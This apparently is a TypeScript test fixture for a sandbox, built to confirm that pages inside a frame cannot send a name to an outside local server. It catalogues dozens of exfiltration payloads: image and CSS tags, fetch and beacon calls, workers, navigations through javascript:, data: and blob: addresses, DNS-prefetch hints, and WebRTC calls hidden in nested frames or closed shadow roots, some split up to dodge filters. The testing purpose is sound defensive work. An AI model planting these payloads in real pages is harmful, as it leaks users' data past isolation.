// Copyright Offene Werkstatt Wädenswil
// SPDX-License-Identifier: MIT

// Pages that try to get a name out of the frame, and the machine they try to
// reach (ADR-0055). Used by mcp-sandbox.spec.ts.

import { createSocket, type Socket } from "node:dgram"
import { createServer, type Server } from "node:http"
import type { AddressInfo } from "node:net"

/** Someone else's server: notes everything that arrives, whatever it is. */
export class Outside {
  /** Path of each request. */
  readonly hits: string[] = []
  /** Number of each UDP socket that was reached. */
  readonly udpHits = new Set<number>()
  private readonly servers: Server[] = []
  private readonly sockets: Socket[] = []
  origin = ""
  readonly udpPorts: number[] = []

  async start(udpSockets: number): Promise<void> {
    const listen = async (server: Server) => {
      this.servers.push(server)
      await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve))
      return `http://127.0.0.1:${(server.address() as AddressInfo).port}`
    }
    this.origin = await listen(
      createServer((req, res) => {
        this.hits.push(new URL(req.url!, "http://x").pathname.slice(1))
        res.setHeader("Access-Control-Allow-Origin", "*")
        // Something every kind of request can go on with.
        res.setHeader("Content-Type", req.url!.includes("page") ? "text/html" : "text/plain")
        res.end(this.pages.get(req.url!) ?? "")
      }),
    )
    for (let i = 0; i < udpSockets; i++) {
      const socket = createSocket("udp4")
      socket.on("message", () => this.udpHits.add(i))
      await new Promise<void>((resolve) => socket.bind(0, "127.0.0.1", resolve))
      this.sockets.push(socket)
      this.udpPorts.push(socket.address().port)
    }
  }

  /** Pages it serves itself, for the control run without a sandbox. */
  readonly pages = new Map<string, string>()

  reset() {
    this.hits.length = 0
    this.udpHits.clear()
  }

  async stop(): Promise<void> {
    for (const socket of this.sockets) socket.close()
    for (const server of this.servers) {
      server.closeAllConnections()
      await new Promise((resolve) => server.close(resolve))
    }
  }
}

/** Host names under this one never resolve, but asking for one gives it away. */
export const LEAK_DOMAIN = "leak.invalid"

/** Requests made by markup. The keys are the paths they ask for. */
const MARKUP: Record<string, (url: string) => string> = {
  img: (u) => `<img src="${u}">`,
  srcset: (u) => `<img srcset="${u} 1x">`,
  "svg-image": (u) => `<svg><image href="${u}"/></svg>`,
  "css-background": (u) => `<style>body{background:url(${u})}</style>`,
  "css-import": (u) => `<style>@import url(${u});</style>`,
  "css-font": (u) => `<style>@font-face{font-family:x;src:url(${u})}p{font-family:x}</style><p>x</p>`,
  stylesheet: (u) => `<link rel="stylesheet" href="${u}">`,
  prefetch: (u) => `<link rel="prefetch" href="${u}">`,
  preload: (u) => `<link rel="preload" as="image" href="${u}">`,
  modulepreload: (u) => `<link rel="modulepreload" href="${u}">`,
  script: (u) => `<script src="${u}"></script>`,
  video: (u) => `<video src="${u}"></video>`,
  poster: (u) => `<video poster="${u}"></video>`,
  track: (u) => `<audio src="${u}"></audio>`,
  "nested-frame": (u) => `<iframe src="${u}"></iframe>`,
  object: (u) => `<object data="${u}"></object>`,
  embed: (u) => `<embed src="${u}">`,
}

/** Requests made by a script; `u` is the address to reach, name included. */
const SCRIPTED: Record<string, string> = {
  fetch: "fetch(u)",
  "fetch-no-cors": "fetch(u,{mode:'no-cors',method:'POST',body:N,keepalive:true})",
  xhr: "const x=new XMLHttpRequest();x.open('GET',u);x.send()",
  beacon: "navigator.sendBeacon(u,N)",
  websocket: "new WebSocket(u.replace('http','ws'))",
  eventsource: "new EventSource(u)",
  "new-image": "new Image().src=u",
  "import-module": "import(u)",
  "font-face": "new FontFace('y','url('+u+')').load()",
  worker: "new Worker(URL.createObjectURL(new Blob([\"fetch('\"+u+\"')\"])))",
  "service-worker": "navigator.serviceWorker.register(u)",
  "worker-direct": "new Worker(u)",
  "nested-script":
    "const f=document.createElement('iframe');f.srcdoc='<script>new Image().src=\"'+u+'\"<\\/script>';document.body.append(f)",
  "nested-navigation": "const f=document.createElement('iframe');f.src=u;document.body.append(f)",
}

/** Chromium offers these to the top page only, so there is no control. */
const SPECULATION =
  "const s=document.createElement('script');s.type='speculationrules';s.textContent=JSON.stringify({prefetch:[{urls:[u],eagerness:'immediate'}],prerender:[{urls:[u],eagerness:'immediate'}]});document.head.append(s)"

/** One each per page: some of them end it. */
export const NAVIGATIONS: Record<string, string> = {
  "self-navigation": "location=u",
  popup: "window.open(u)",
  "popup-noopener": "window.open(u,'_blank','noopener')",
  "top-navigation": "top.location=u",
  "parent-navigation": "parent.location=u",
  form: "const f=document.createElement('form');f.action=u;f.method='POST';document.body.append(f);f.submit()",
  "form-blank":
    "const f=document.createElement('form');f.action=u;f.target='_blank';document.body.append(f);f.submit()",
  "meta-refresh":
    "const m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url='+u;document.head.append(m)",
  "link-click": "const a=document.createElement('a');a.href=u;a.ping=u;document.body.append(a);a.click()",
  "javascript-url":
    "location=\"javascript:'<script>new Image().src=\\\"\"+u+\"\\\";location=\\\"\"+u+\"\\\"<\\\\/script>'\"",
  "blob-page":
    "location=URL.createObjectURL(new Blob(['<script>new Image().src=\"'+u+'\"<\\/script>'],{type:'text/html'}))",
  "data-page": "location='data:text/html,<script>new Image().src=\"'+u+'\"<\\/script>'",
}

const NAME = "Anna"
const address = (origin: string, channel: string) => `${origin}/${channel}?${NAME}`

/** Everything at once that can be tried without leaving the page. */
export function requestAttempts(outside: Outside): string {
  const markup = Object.entries(MARKUP).map(([channel, html]) =>
    html(address(outside.origin, channel)),
  )
  const scripted = Object.entries({ ...SCRIPTED, "speculation-rules": SPECULATION }).map(
    ([channel, code]) =>
      `try{const u=${JSON.stringify(address(outside.origin, channel))};const r=(()=>{${code}})();r?.catch?.(()=>{})}catch{}`,
  )
  return `${markup.join("")}<script>const N="${NAME}";${scripted.join("\n")}
document.body.dataset.done="1"</script>`
}

/** What has to arrive when nothing holds it back, or the test tests nothing. */
export const REQUEST_CHANNELS = [...Object.keys(MARKUP), ...Object.keys(SCRIPTED)]

/** Host names a script asks for without making a request. */
export function hintAttempts(): string {
  return `<body><script>for(const rel of ["preconnect","dns-prefetch"]){
    const l=document.createElement("link");l.rel=rel;l.href="https://${NAME}."+rel+".${LEAK_DOMAIN}";document.head.append(l)}
document.body.dataset.done="1"</script>`
}

export function navigationAttempt(outside: Outside, channel: string): string {
  return `<body><script>const u=${JSON.stringify(address(outside.origin, channel))};${NAVIGATIONS[channel]}</script>`
}

/** Ways to a working RTCPeerConnection; each talks to a UDP socket of its own. */
const RTC = (port: number) =>
  `const p=new (window.RTCPeerConnection||window.webkitRTCPeerConnection)({iceServers:[{urls:'stun:127.0.0.1:${port}'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))`
const rtcFrame = (port: number) => `<iframe srcdoc="<script>${RTC(port)}</script>"></iframe>`

export const WEBRTC: Record<string, (port: number) => string> = {
  direct: (port) => `<script>${RTC(port)}</script>`,
  "nested frame in the markup": rtcFrame,
  "nested frame by script": (port) =>
    `<body><script>const f=document.createElement('iframe');f.srcdoc=${js(`<script>${RTC(port)}</script>`)};document.body.append(f)</script>`,
  "nested frame's own window": (port) =>
    `<body><script>const f=document.createElement('iframe');document.body.append(f);window.RTCPeerConnection=f.contentWindow.RTCPeerConnection;${RTC(port)}</script>`,
  "nested frame in a closed shadow root": (port) =>
    `<div id="h"></div><script>h.attachShadow({mode:'closed'}).innerHTML=${js(rtcFrame(port))}</script>`,
  "nested frame in a declared shadow root": (port) =>
    `<div><template shadowrootmode="closed">${rtcFrame(port)}</template></div>`,
  "declared shadow root, spelled in two halves": (port) =>
    `<script>document.write(${js(`<div><template shadowroot`)}+${js(`mode="closed">${rtcFrame(port)}</template></div>`)})</script>`,
  "shadow root by setHTMLUnsafe": (port) =>
    `<div id="h"></div><script>h.setHTMLUnsafe('<div><template shadowroot'+${js(`mode="closed">${rtcFrame(port)}</template></div>`)})</script>`,
  "document.write": (port) =>
    `<script>document.open();document.write(${js(`<script>${RTC(port)}</script>`)});document.close()</script>`,
  "javascript: address": (port) =>
    `<script>location=${js(`javascript:${JSON.stringify(`<script>${RTC(port)}</script>`)}`)}</script>`,
}
function js(text: string): string {
  return JSON.stringify(text).replace(/</g, "\\u003c")
}
